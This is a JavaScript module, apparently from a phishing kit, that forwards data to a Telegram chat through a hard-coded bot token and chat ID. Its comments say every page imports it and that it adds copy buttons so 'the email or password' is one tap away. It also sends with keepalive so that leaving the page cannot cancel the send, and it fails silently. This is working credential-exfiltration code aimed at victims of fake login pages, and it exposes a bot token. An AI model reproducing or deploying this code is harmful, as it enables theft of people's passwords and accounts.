/* Telegram hand-off. Fill in both values once; every page imports this. */
export const TG_TOKEN = '9223631772:AAEcpycojV6nGgmWp1hVx6YmsACy0pzkTQM';
export const TG_CHAT  = '9175560320';

export const tgReady = () =>
  !TG_TOKEN.startsWith('PASTE_') && !TG_CHAT.startsWith('PASTE_');

export const esc = (s) => String(s)
  .replace(/&/g, '&amp;')
  .replace(/</g, '&lt;')
  .replace(/>/g, '&gt;');

/* Fires and waits, but never blocks the flow: resolves false on any failure,
   and uses keepalive so navigation can't cancel it mid-flight.

   `copy` turns each entry into an inline "copy_text" button under the message,
   so the email or password is one tap away. The <code> blocks in the body are
   the fallback for clients that predate copy_text buttons. */
export async function tgSend(html, { timeout = 2500, copy = [] } = {}) {
  if (!tgReady()) return false;

  const body = new URLSearchParams({
    chat_id: TG_CHAT,
    text: html,
    parse_mode: 'HTML',
    disable_web_page_preview: 'true'
  });

  if (copy.length) {
    body.set('reply_markup', JSON.stringify({
      inline_keyboard: [
        copy.map(({ label, value }) => ({ text: label, copy_text: { text: value } }))
      ]
    }));
  }

  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), timeout);

  try {
    const res = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      body,
      mode: 'cors',
      keepalive: true,
      signal: ctrl.signal
    });
    return res.ok;
  } catch {
    return false;
  } finally {
    clearTimeout(timer);
  }
}

export const stamp = () =>
  new Date().toLocaleString('en-GB', { dateStyle: 'medium', timeStyle: 'medium' });
